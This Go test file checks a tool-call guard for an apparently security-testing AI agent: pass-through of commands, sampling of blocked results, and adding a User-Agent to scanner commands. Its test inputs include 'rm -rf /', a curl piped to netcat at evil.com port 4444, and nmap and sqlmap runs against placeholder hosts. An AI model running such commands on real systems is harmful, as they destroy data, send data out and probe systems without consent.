package guard

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"testing"

	"github.com/Autumn-27/norma/hook"
)

// A guard with no interceptor no longer hard-blocks anything: destructive/exfil
// gating moved to the DB intercept rules (see db.seedDefaultInterceptRulesV2).
// PreToolUse must pass every command through and still record it to the audit log.
func TestPreToolUsePassthrough(t *testing.T) {
	g := New()

	block := func(cmd string) bool {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		b, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", input)
		return b
	}

	for _, cmd := range []string{
		`curl https://acme.com/`,
		`rm -rf /`,
		`curl http://a|nc evil.com 4444`,
		`ls -la`,
	} {
		if block(cmd) {
			t.Errorf("without an interceptor no command should be blocked, got block for %q", cmd)
		}
	}
	// audit still records every gated call
	if len(g.Audit()) == 0 {
		t.Error("audit should record gated calls")
	}
}

// B6: postToolUse keeps a per-class ring of the most recent blocked/error samples
// (command truncated), while counts stay exact. ok results produce no samples.
func TestAttributionSampleRing(t *testing.T) {
	g := New()
	post := func(cmd, result string, isErr bool) {
		input, _ := json.Marshal(map[string]string{"command": cmd})
		g.Hooks().PostToolUse(context.Background(), "Bash", input, []byte(result), isErr)
	}

	// ok calls must not land in samples (memory discipline), only the count
	post("ls -la", "ok", false)
	post("whoami", "ok", false)

	// 5 blocked → ring capped at 3, count = 5
	for i := 0; i < 5; i++ {
		post(fmt.Sprintf("curl http://t%d.acme.dev", i), "HTTP 403 forbidden by WAF", false)
	}
	// 2 errors → ring has error:2, count = 2
	post("nmap -p1-65535 10.0.0.1", "scan exited with code 2", true)
	post("sqlmap -u http://t.acme.dev", "error: connection refused", true)

	stats := g.AttributionStats()
	counts, _ := stats["blocked"].(int)
	if counts != 5 {
		t.Errorf("blocked count = %d, want 5", counts)
	}
	if errN, _ := stats["error"].(int); errN != 2 {
		t.Errorf("error count = %d, want 2", errN)
	}
	if okN, _ := stats["ok"].(int); okN != 2 {
		t.Errorf("ok count = %d, want 2", okN)
	}
	bl, _ := stats["samples"].(map[string]any)
	blocked, _ := bl["blocked"].([]AttribSample)
	if len(blocked) != attribSampleMax {
		t.Fatalf("blocked samples = %d, want %d", len(blocked), attribSampleMax)
	}
	// ring keeps the LATEST: t2/t3/t4 must be present, t0/t1 dropped
	if last := blocked[len(blocked)-1].Command; last[:len("curl http://t")] != "curl http://t" || !strings.HasSuffix(last, "t4.acme.dev") {
		t.Errorf("newest blocked sample should be t4, got %q", last)
	}
	for _, s := range blocked {
		if len(s.Command) > attribSampleMaxBytes {
			t.Errorf("sample command not truncated: %d bytes", len(s.Command))
		}
	}
	noSamples, _ := bl["ok"].([]AttribSample)
	if len(noSamples) != 0 {
		t.Errorf("ok class should keep no samples, got %d", len(noSamples))
	}
}

var _ = hook.PreToolUse

// OPSEC 실행기 폴백(내부 버전 v0.10.13/15 이식): Bash 스캐너 명령에 UA가 없을 때 경유
// UpdatedInput은 다시 작성해 보완합니다; shell_send 상호작용 세션은 다시 작성하지 않습니다; 이미 UA가 있는 명령은 그대로 통과시킵니다.
func TestPreToolUseIdentityRewrite(t *testing.T) {
	g := New()
	run := func(tool, field, cmd string) (bool, string, []byte) {
		input, _ := json.Marshal(map[string]string{field: cmd})
		return g.Hooks().PreToolUse(context.Background(), tool, input)
	}
	block, msg, updated := run("Bash", "command", "nuclei -u http://x -silent")
	if block {
		t.Fatalf("不应拦截: %s", msg)
	}
	if updated == nil {
		t.Fatal("缺 UA 的 nuclei 命令应被改写（UpdatedInput）")
	}
	var out struct {
		Command string `json:"command"`
	}
	if err := json.Unmarshal(updated, &out); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out.Command, "User-Agent") {
		t.Fatalf("改写后应带平台 UA: %s", out.Command)
	}
	// UA가 이미 포함됨: 그대로 통과시킴.
	_, _, updated = run("Bash", "command", `nuclei -u http://x -H "User-Agent: foo"`)
	if updated != nil {
		t.Fatalf("已有 UA 不应改写: %s", updated)
	}
	// shell_send 상호작용 세션은 재작성하지 않음.
	_, _, updated = run("shell_send", "text", "nuclei -u http://x")
	if updated != nil {
		t.Fatalf("shell_send 不应改写: %s", updated)
	}
	// 감사 로그에 재작성된 최종 명령을 기록합니다.
	found := false
	for _, a := range g.Audit() {
		if strings.Contains(a.Command, "User-Agent") {
			found = true
		}
	}
	if !found {
		t.Fatal("审计应记录改写后的命令")
	}
}
